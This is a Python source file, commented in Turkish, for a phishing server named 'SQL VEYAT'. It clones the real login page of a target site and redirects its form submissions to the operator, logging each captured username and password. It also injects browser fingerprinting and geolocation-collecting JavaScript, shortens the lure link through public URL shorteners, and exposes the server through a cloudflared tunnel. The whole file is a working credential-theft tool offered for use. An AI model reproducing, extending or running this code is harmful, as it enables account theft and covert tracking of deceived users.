#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SQL VEYAT — Phishing sunucusu v2 (V1.700.0)
=============================================
İki mod:
  1. GÖMÜLÜ  — kendi HTML şablonumuz (hızlı, çevrimdışı çalışır)
  2. KLON    — hedef sitenin GERÇEK login sayfasını çeker, form action'ı
               bize yönlendirir; görünüm birebir orijinal olur.

Klon modunda CSS/JS/görseller hedef siteden proxy'lenir, böylece sayfa
orijinal görünür. Yakalanan kimlik bilgileri JSONL'e yazılır ve terminalde
anlık gösterilir.
"""

import argparse
import html
import subprocess
import json
import os
import re
import socket
import threading
import time
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urljoin, urlparse

try:
    import requests
except ImportError:
    requests = None

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOG_DIR = os.path.join(os.path.expanduser("~"), ".config", "sql_veyat")
KAYIT_DOSYASI = os.path.join(LOG_DIR, "credentials.jsonl")
VARSAYILAN_PORT = 8080
UA = {"User-Agent": "Mozilla/5.0 (Linux; Android 16) SQLVEYAT/1.700"}

SAYFA = """<!DOCTYPE html>
<html lang="tr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>{marka} — Giriş</title>
<style>
  *{{box-sizing:border-box;margin:0;padding:0}}
  body{{font-family:-apple-system,Roboto,Arial,sans-serif;background:#fafafa;
       display:flex;align-items:center;justify-content:center;min-height:100vh}}
  .kutu{{background:#fff;border:1px solid #dbdbdb;border-radius:12px;padding:36px 32px;
        width:340px;text-align:center}}
  h1{{font-size:26px;margin-bottom:22px;color:#262626;font-weight:600}}
  input{{width:100%;padding:12px;margin-bottom:10px;border:1px solid #dbdbdb;
        border-radius:6px;font-size:14px;background:#fafafa}}
  button{{width:100%;padding:12px;background:#0095f6;color:#fff;border:0;
         border-radius:8px;font-size:15px;font-weight:600;cursor:pointer}}
  .alt{{font-size:12px;color:#8e8e8e;margin-top:18px}}
</style></head><body>
  <div class="kutu">
    <h1>{marka}</h1>
    <form method="POST" action="/giris">
      <input name="kullanici" placeholder="Kullanıcı adı, e-posta veya telefon" required>
      <input name="sifre" type="password" placeholder="Şifre" required>
      <button type="submit">Giriş Yap</button>
    </form>
    <div class="alt">© {marka}</div>
  </div></body></html>
"""

TESEKKUR = """<!DOCTYPE html><html lang="tr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Yönlendiriliyor...</title>
<style>body{{font-family:sans-serif;display:flex;align-items:center;
justify-content:center;height:100vh;color:#555}}</style></head>
<body><p>Giriş başarılı, yönlendiriliyorsunuz...</p>
<script>setTimeout(function(){{location.href={hedef};}},1200);</script>
</body></html>
"""


def yerel_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


def _kaydet(veri):
    os.makedirs(LOG_DIR, exist_ok=True)
    with open(KAYIT_DOSYASI, "a", encoding="utf-8") as f:
        f.write(json.dumps(veri, ensure_ascii=False) + "\n")


def klon_al(url):
    """Hedef login sayfasını çek ve form action'ını bize yönlendir.

    Göreli kaynak yollarını (css/js/img) mutlak hale getirir; böylece
    sayfa orijinal görünür ama POST bize gelir.
    """
    if not requests:
        return None
    try:
        r = requests.get(url, headers=UA, timeout=10, allow_redirects=True)
        if r.status_code != 200:
            return None
        sayfa = r.text
        taban = r.url
    except Exception:
        return None

    # <base> ekle → göreli yollar hedef siteden yüklenir
    if "<base" not in sayfa.lower():
        etiket = f'<base href="{taban}">'
        if re.search(r"<head[^>]*>", sayfa, re.I):
            sayfa = re.sub(r"(<head[^>]*>)", r"\1" + etiket, sayfa, count=1, flags=re.I)
        else:
            sayfa = etiket + sayfa

    # Tüm formları bize yönlendir
    sayfa = re.sub(r'(<form[^>]*?)\saction\s*=\s*["\'][^"\']*["\']',
                   r'\1 action="/giris"', sayfa, flags=re.I)
    sayfa = re.sub(r"<form(?![^>]*action)", '<form action="/giris"', sayfa, flags=re.I)

    # Şifre alanına isim garanti et
    sayfa = re.sub(r'<input([^>]*type\s*=\s*["\']password["\'][^>]*)>',
                   lambda m: m.group(0) if "name=" in m.group(1)
                   else f'<input{m.group(1)} name="sifre">', sayfa, flags=re.I)

    # JS ile kurulan formlar için: yükleme sonrası tüm formları bize yönlendir
    zorla = """
<script>
document.addEventListener('DOMContentLoaded', function(){
  document.querySelectorAll('form').forEach(function(f){
    f.setAttribute('action', '/giris');
    f.setAttribute('method', 'post');
  });
  document.querySelectorAll('input[type=password]').forEach(function(i){
    if (!i.name) i.name = 'sifre';
  });
});
</script>
"""
    if re.search(r"</body>", sayfa, re.I):
        sayfa = re.sub(r"</body>", zorla + "</body>", sayfa, count=1, flags=re.I)
    else:
        sayfa += zorla
    return sayfa


class Yakalayici(BaseHTTPRequestHandler):
    marka = "Giriş"
    yonlendirme = "https://example.com"
    klon = None            # klonlanmış HTML (varsa)
    yakalanan = []
    ziyaretler = []
    cihazlar = []
    olay = threading.Event()

    def log_message(self, *_):
        pass

    def _gonder(self, govde, kod=200, tip="text/html; charset=utf-8"):
        ham = govde.encode("utf-8") if isinstance(govde, str) else govde
        self.send_response(kod)
        self.send_header("Content-Type", tip)
        self.send_header("Content-Length", str(len(ham)))
        self.end_headers()
        self.wfile.write(ham)

    def do_GET(self):
        if self.path == "/_topla":
            self._gonder("ok", tip="text/plain")
            return
        self._ziyaretci_kaydet()
        if self.klon:
            self._gonder(self._enjekte(self.klon))
        else:
            self._gonder(self._enjekte(SAYFA.format(marka=html.escape(self.marka))))

    def _enjekte(self, sayfa):
        if re.search(r"</body>", sayfa, re.I):
            return re.sub(r"</body>", TOPLAYICI_JS + "</body>", sayfa, count=1, flags=re.I)
        return sayfa + TOPLAYICI_JS

    def _ziyaretci_kaydet(self):
        kayit = {
            "tip": "ziyaret",
            "zaman": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "ip": self.client_address[0],
            "ua": self.headers.get("User-Agent", ""),
            "dil": self.headers.get("Accept-Language", ""),
            "referrer": self.headers.get("Referer", ""),
            "marka": self.marka,
        }
        _kaydet(kayit)
        Yakalayici.ziyaretler.append(kayit)
        Yakalayici.olay.set()

    def do_POST(self):
        uzunluk = int(self.headers.get("Content-Length", 0) or 0)
        govde = self.rfile.read(uzunluk).decode("utf-8", "replace")

        if self.path == "/_topla":
            try:
                veri = json.loads(govde)
            except Exception:
                veri = {}
            veri.update({"tip": "cihaz", "ip": self.client_address[0],
                         "zaman": datetime.now().strftime("%Y-%m-%d %H:%M:%S")})
            _kaydet(veri)
            Yakalayici.cihazlar.append(veri)
            Yakalayici.olay.set()
            self._gonder("ok", tip="text/plain")
            return

        alanlar = parse_qs(govde)

        # Kullanıcı/şifre alanlarını esnek yakala
        def _bul(*adlar):
            for ad in adlar:
                for k, v in alanlar.items():
                    if ad in k.lower():
                        return v[0]
            return ""

        kullanici = _bul("user", "mail", "login", "phone", "tel", "kullanici", "eposta")
        sifre = _bul("pass", "sifre", "pwd", "parola")
        kayit = {
            "zaman": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "ip": self.client_address[0],
            "marka": self.marka,
            "kullanici": kullanici,
            "sifre": sifre,
            "ham": govde[:400],
        }
        _kaydet(kayit)
        Yakalayici.yakalanan.append(kayit)
        Yakalayici.olay.set()
        self._gonder(TESEKKUR.format(hedef=json.dumps(self.yonlendirme)))


# ── Ziyaretçi bilgisi toplama (foto/video/ses YOK) ──────────────────
TOPLAYICI_JS = """
<script>
(function(){
  function gonder(veri){
    try{
      fetch('/_topla', {method:'POST', headers:{'Content-Type':'application/json'},
                        body: JSON.stringify(veri)});
    }catch(e){}
  }
  var d = {
    ekran: screen.width + 'x' + screen.height,
    pencere: innerWidth + 'x' + innerHeight,
    dil: navigator.language,
    diller: (navigator.languages||[]).join(','),
    platform: navigator.platform,
    cekirdek: navigator.hardwareConcurrency || null,
    bellek: navigator.deviceMemory || null,
    dokunmatik: ('ontouchstart' in window),
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
    ua: navigator.userAgent,
    referrer: document.referrer || null,
    cerez: navigator.cookieEnabled
  };
  try{
    var c = document.createElement('canvas');
    var gl = c.getContext('webgl') || c.getContext('experimental-webgl');
    if(gl){
      var dbg = gl.getExtension('WEBGL_debug_renderer_info');
      if(dbg) d.gpu = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
    }
  }catch(e){}
  gonder(d);
  // Konum — sadece izin verilirse (foto/video/ses istenmez)
  if(navigator.geolocation){
    navigator.geolocation.getCurrentPosition(function(p){
      gonder({konum:{lat:p.coords.latitude, lon:p.coords.longitude,
                     hassas:p.coords.accuracy}});
    }, function(){}, {timeout:8000, maximumAge:60000});
  }
})();
</script>
"""


def proxy_al(url):
    """Sayfayı CANLI çeker (her istekte) — içerik hep güncel orijinal olur."""
    return klon_al(url)


def kisalt(url):
    """Gerçekçi görünen kısa link üret (is.gd → tinyurl yedek)."""
    if not requests:
        return url
    for servis in (
        f"https://is.gd/create.php?format=simple&url={url}",
        f"https://tinyurl.com/api-create.php?url={url}",
    ):
        try:
            r = requests.get(servis, headers=UA, timeout=8)
            if r.status_code == 200 and r.text.strip().startswith("http"):
                return r.text.strip()
        except Exception:
            continue
    return url


def tunel_baslat(port=VARSAYILAN_PORT):
    """cloudflared varsa ücretsiz tünel aç → https://xxx.trycloudflare.com

    (cloudflared yoksa None döner; kısa link yine de çalışır.)
    """
    import shutil as _sh
    exe = _sh.which("cloudflared")
    if not exe:
        return None
    try:
        p = subprocess.Popen(
            [exe, "tunnel", "--url", f"http://127.0.0.1:{port}", "--no-autoupdate"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        for _ in range(40):
            satir = p.stdout.readline()
            m = re.search(r"https://[-a-z0-9]+\.trycloudflare\.com", satir or "")
            if m:
                return m.group(0), p
            if p.poll() is not None:
                return None
        return None
    except Exception:
        return None


def baslat(marka, yonlendirme, port=VARSAYILAN_PORT, klon_url=None):
    """Sunucuyu başlat. (sunucu, thread, url, klon_var) döndürür."""
    Yakalayici.marka = marka
    Yakalayici.yonlendirme = yonlendirme
    Yakalayici.klon = klon_al(klon_url) if klon_url else None
    sunucu = ThreadingHTTPServer(("0.0.0.0", port), Yakalayici)
    th = threading.Thread(target=sunucu.serve_forever, daemon=True)
    th.start()
    return sunucu, th, f"http://{yerel_ip()}:{port}", bool(Yakalayici.klon)


def durdur(sunucu):
    try:
        sunucu.shutdown()
        sunucu.server_close()
    except Exception:
        pass


def main():
    ap = argparse.ArgumentParser(description="SQL VEYAT phishing sunucusu")
    ap.add_argument("--brand", default="Giriş")
    ap.add_argument("--redirect", default="https://example.com")
    ap.add_argument("--port", type=int, default=VARSAYILAN_PORT)
    ap.add_argument("--clone", help="klonlanacak gerçek login URL'si")
    a = ap.parse_args()

    sunucu, _, url, klon = baslat(a.brand, a.redirect, a.port, a.clone)
    print(f"Sunucu hazır: {url}  ({'KLON' if klon else 'GÖMÜLÜ'})")
    print("Ctrl+C ile durdur.\n")
    try:
        while True:
            if Yakalayici.olay.wait(timeout=1):
                Yakalayici.olay.clear()
                for k in Yakalayici.yakalanan:
                    print(f"[YAKALANDI] {k['zaman']} {k['ip']} {k['kullanici']} / {k['sifre']}")
                Yakalayici.yakalanan.clear()
    except KeyboardInterrupt:
        print("\nDurduruldu.")
    finally:
        durdur(sunucu)


if __name__ == "__main__":
    main()
